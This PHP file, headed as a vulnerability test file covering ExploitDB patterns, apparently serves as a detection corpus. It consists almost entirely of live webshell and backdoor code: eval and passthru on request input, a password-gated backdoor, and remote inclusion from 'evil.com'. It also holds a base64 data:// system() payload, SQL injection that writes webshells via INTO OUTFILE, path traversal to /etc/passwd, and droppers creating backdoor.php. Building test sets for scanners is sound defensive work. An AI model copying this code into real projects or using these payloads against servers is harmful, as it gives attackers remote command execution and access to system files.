<?php
// ============================================================
// PHP Vulnerability Test File — ExploitDB Pattern Coverage
// ============================================================

// EDB-33307: <?php eval($_GET[c]);?>
eval($_GET['cmd']);

// EDB-38783, EDB-8725: @eval($_POST[...]) webshell
@eval($_POST['hamed']);

// EDB-40753: eval(base64_decode($_POST[...]))
eval(base64_decode($_POST['0x4148']));

// EDB-12510: get_magic_quotes_gpc() + eval
$backdoor = get_magic_quotes_gpc() ? eval(stripslashes($_GET["e"])) : eval($_GET["e"]);

// EDB-30488, EDB-4144: passthru webshell
passthru($_GET['cmd']);

// EDB-2087: passthru one-liner
$CODE = 'suntzu<?php passthru($_GET[cmd]);die;?>suntzu';

// EDB-1478: include with passthru via error.php
// http://target/error.php?<?passthru($_GET[cmd]);?>

// EDB-6706: conditional passthru or eval
isset($_GET['pc']) ? (eval(urldecode(stripslashes($_GET['pc'])))) : (isset($_GET['sc']) ? (passthru(urldecode(stripslashes($_GET['sc'])))) : header('Location:/'));

// EDB-4639 / EDB-30792: password-gated backdoor
if (@stripslashes($_POST['p']) == 'ZCShY8FjtEhIF8LZ') { @eval(@stripslashes($_POST['e'])); exit; }

// EDB-9001: assert via die(eval(...))
die(eval(stripslashes($_REQUEST['o_o'])));

// EDB-17514: foreach eval
foreach ($_GET as $k => $v) if ($k === "eval") eval($v);

// EDB-8376: INTO OUTFILE webshell via SQLi
$usr = "' AND 0 UNION SELECT null,'<?php passthru($_GET[cmd]);?>' INTO OUTFILE '/var/www/html/sh.php' FROM users LIMIT 1/*";

// EDB-6001: RFI via include
include($_GET['lang']);
require($_POST['file']);
include_once('http://evil.com/shell.txt');

// EDB-24149: PHP wrapper RFI
include('php://input');
include('php://filter/convert.base64-encode/resource=index.php');
include('data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=');

// EDB-2436: include($page) RFI
$page = $_GET['page'];
include($page . '.php');

// LFI: directory traversal
$file = $_GET['file'];
include('../../../etc/passwd');
include('..\\..\\boot.ini');

// Null byte bypass (PHP < 5.3.4)
include($_GET['page'] . '%00.php');

// EDB-1478 LFI pattern
// http://target/include.php?path=../../../../etc/passwd%00.php

// SQLi auth bypass (EDB-17562, ExtCalendar)
// Cookie: ext20_username=admin ' or '1'='1; ext20_password=admin ' or '1'='1

// Blind SQLi time-based
// ?id=1 AND SLEEP(5)--
// ?id=1 AND BENCHMARK(10000000,MD5('x'))--

// INTO OUTFILE
$sqli = "SELECT * FROM users WHERE id=" . $_GET['id'] . " INTO OUTFILE '/var/www/shell.php'";

// EDB-23856: unserialize object injection
$data = unserialize($_COOKIE['user_data']);
$obj  = unserialize(base64_decode($_POST['payload']));

// EDB-6368: AWStats Totals CMDi
exec("cat " . $_GET['file'] . " | grep " . $_GET['pattern']);

// SSRF via curl
$url = $_GET['url'];
$ch  = curl_init($url);
curl_exec($ch);

// SSRF via file_get_contents
$content = file_get_contents($_GET['fetch']);

// Webshell dropper (EDB-40753)
fwrite(fopen("0x4148.php", "w+"), '<?php eval(base64_decode($_POST["0x4148"])); ?>');
file_put_contents("backdoor.php", "<?php passthru($_GET['cmd']); ?>");
?>
